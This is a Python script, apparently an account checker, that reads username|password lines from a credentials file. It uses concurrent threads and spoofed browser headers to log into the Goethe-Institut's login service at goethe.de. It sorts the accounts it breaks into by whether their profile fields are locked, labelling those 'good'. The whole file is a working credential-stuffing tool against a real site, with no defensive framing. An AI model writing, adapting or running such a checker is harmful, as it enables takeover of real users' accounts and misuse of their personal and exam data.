import requests
import time
import re
import threading
from urllib.parse import urlparse
from bs4 import BeautifulSoup
from concurrent.futures import ThreadPoolExecutor, as_completed

def read_credentials(filename):
    """Read credentials from text file in username|password|extra|extra format"""
    credentials = []
    try:
        with open(filename, 'r', encoding='utf-8') as file:
            for line_num, line in enumerate(file, 1):
                line = line.strip()
                if line and '|' in line:
                    parts = line.split('|')
                    if len(parts) >= 2:  # Need at least username and password
                        username = parts[0].strip()
                        password = parts[1].strip()
                        credentials.append((username, password))
    except FileNotFoundError:
        print(f"❌ Error: File '{filename}' not found")
        return []
    except Exception as e:
        print(f"❌ Error reading file: {e}")
        return []
    return credentials

def extract_execution_token(html_content):
    """Extract the execution token from the login page HTML"""
    try:
        soup = BeautifulSoup(html_content, 'html.parser')
        execution_input = soup.find('input', {'name': 'execution'})
        if execution_input and execution_input.get('value'):
            return execution_input['value']
        
        pattern = r'<input[^>]*name="execution"[^>]*value="([^"]*)"'
        match = re.search(pattern, html_content)
        if match:
            return match.group(1)
        return None
    except:
        return None

def analyze_login_result(final_content, final_url, final_status):
    """Analyze the final page to determine login status and restrictions"""
    if final_status == 200 and "my.goethe.de/kdf/fe/user/profile" in final_url:
        # Check for field restrictions (locked fields indicate good account)
        has_restrictions = ('readonly=\'true\'' in final_content and 
                          'icon-locked' in final_content and
                          final_content.count('readonly=\'true\'') > 2)
        
        return {
            'login_success': True,
            'has_lock': has_restrictions,
            'status': 'LOGIN_SUCCESS_WITH_LOCK' if has_restrictions else 'LOGIN_SUCCESS_NO_LOCK'
        }
    else:
        return {
            'login_success': False,
            'has_lock': False,
            'status': 'LOGIN_FAILED'
        }

def perform_login(session, login_url, username, password, execution_token):
    """Perform the actual login POST request"""
    post_data = {
        'username': username,
        'password': password,
        'execution': execution_token,
        '_eventId': 'submit',
        'geolocation': ''
    }
    
    headers = {
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'Accept-Encoding': 'gzip, deflate, br, zstd',
        'Accept-Language': 'en-US,en;q=0.9',
        'Cache-Control': 'max-age=0',
        'Connection': 'keep-alive',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Host': 'login.goethe.de',
        'Origin': 'https://login.goethe.de',
        'Referer': login_url,
        'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
    }
    
    try:
        response = session.post(login_url, data=post_data, headers=headers, allow_redirects=False)
        if response.status_code in [302, 301]:
            redirect_url = response.headers.get('Location')
            return follow_post_login_redirects(session, redirect_url)
        else:
            return response.text, response.status_code, login_url
    except:
        return None, None, None

def follow_post_login_redirects(session, redirect_url):
    """Follow redirects after successful login"""
    current_url = redirect_url
    redirect_count = 0
    max_redirects = 10
    
    while redirect_count < max_redirects:
        parsed_url = urlparse(current_url)
        host = parsed_url.netloc
        
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'Accept-Encoding': 'gzip, deflate, br, zstd',
            'Accept-Language': 'en-US,en;q=0.9',
            'Connection': 'keep-alive',
            'Host': host,
            'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
        }
        
        try:
            response = session.get(current_url, headers=headers, allow_redirects=False)
            
            if response.status_code in [302, 301]:
                location = response.headers.get('Location')
                if location.startswith('/'):
                    base_url = f"{parsed_url.scheme}://{parsed_url.netloc}"
                    current_url = base_url + location
                else:
                    current_url = location
                redirect_count += 1
                time.sleep(0.5)
            else:
                return response.text, response.status_code, current_url
        except:
            return None, None, current_url
    
    return None, None, current_url

def check_single_account(username, password):
    """Check a single account and return results"""
    session = requests.Session()
    
    try:
        # Step 1: Initial request
        url1 = "https://www.goethe.de/services/cas/login/goethe/?locale=en&targetURL=https://my.goethe.de/kdf/pro&langId=1&module=default"
        headers1 = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36'
        }
        
        response1 = session.get(url1, headers=headers1, allow_redirects=False)
        if response1.status_code != 302:
            return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}
        
        # Step 2: Follow first redirect
        redirect_url = response1.headers.get('Location')
        response2 = session.get(redirect_url, headers=headers1, allow_redirects=False)
        if response2.status_code != 302:
            return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}
        
        # Step 3: Follow second redirect
        redirect_url2 = response2.headers.get('Location')
        response3 = session.get(redirect_url2, headers=headers1, allow_redirects=False)
        if response3.status_code != 302:
            return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}
        
        # Step 4: Get login page
        redirect_url3 = response3.headers.get('Location')
        response4 = session.get(redirect_url3, headers=headers1, allow_redirects=False)
        
        # Extract execution token
        execution_token = extract_execution_token(response4.text)
        if not execution_token:
            return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}
        
        # Perform login
        final_content, final_status, final_url = perform_login(session, redirect_url3, username, password, execution_token)
        
        if final_content is None:
            return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}
        
        # Analyze result
        analysis = analyze_login_result(final_content, final_url, final_status)
        analysis['username'] = username
        return analysis
        
    except Exception as e:
        return {'username': username, 'login_success': False, 'has_lock': False, 'status': 'ERROR'}

def main():
    credentials_file = "credentials.txt"
    
    print("🔐 GOETHE ACCOUNT VALIDATOR")
    print("═" * 50)
    
    credentials = read_credentials(credentials_file)
    if not credentials:
        print("❌ No credentials found in credentials.txt")
        return
    
    print(f"📋 Validating {len(credentials)} accounts...\n")
    
    results = []
    
    # Use ThreadPoolExecutor for concurrent checking
    with ThreadPoolExecutor(max_workers=5) as executor:
        # Submit all tasks
        future_to_username = {
            executor.submit(check_single_account, username, password): username 
            for username, password in credentials
        }
        
        # Collect results as they complete
        for future in as_completed(future_to_username):
            username = future_to_username[future]
            try:
                result = future.result()
                results.append(result)
                
                # Show progress
                if result['login_success']:
                    if result['has_lock']:
                        print(f"✅ {username} - VERIFIED (LOCKED)")
                    else:
                        print(f"⚠️  {username} - NO LOCK")
                else:
                    print(f"❌ {username} - INCORRECT PASSWORD")
                    
            except Exception as e:
                print(f"❌ {username} - ERROR")
                results.append({
                    'username': username, 
                    'login_success': False, 
                    'has_lock': False, 
                    'status': 'ERROR'
                })
    
    # Sort results: Good accounts (with lock) first, then bad accounts (no lock), then failed
    results.sort(key=lambda x: (
        not x['login_success'],  # Failed logins last
        x['login_success'] and not x['has_lock']  # No lock accounts in middle
    ))
    
    print("\n" + "═" * 60)
    print("📊 ACCOUNT STATUS")
    print("═" * 60)
    
    verified_accounts = []
    no_lock_accounts = []
    incorrect_password = []
    
    for result in results:
        username = result['username']
        if result['login_success']:
            if result['has_lock']:
                verified_accounts.append(username)
                print(f"✅ VERIFIED: {username}")
            else:
                no_lock_accounts.append(username)
                print(f"⚠️  NO LOCK:  {username}")
        else:
            incorrect_password.append(username)
            print(f"❌ INVALID:  {username}")
    
    print("\n" + "═" * 60)
    print("📈 SUMMARY")
    print("═" * 60)
    print(f"🟢 VERIFIED ACCOUNTS: {len(verified_accounts)}")
    if verified_accounts:
        for acc in verified_accounts:
            print(f"   ✅ {acc}")
    
    print(f"\n🟡 NO LOCK ACCOUNTS: {len(no_lock_accounts)}")
    if no_lock_accounts:
        for acc in no_lock_accounts:
            print(f"   ⚠️  {acc}")
    
    print(f"\n🔴 INCORRECT PASSWORD: {len(incorrect_password)}")
    if incorrect_password:
        for acc in incorrect_password:
            print(f"   ❌ {acc}")
    
    print(f"\n📊 TOTAL: {len(results)} | VERIFIED: {len(verified_accounts)} | NO LOCK: {len(no_lock_accounts)} | INVALID: {len(incorrect_password)}")
    print("═" * 60)

if __name__ == "__main__":
    main()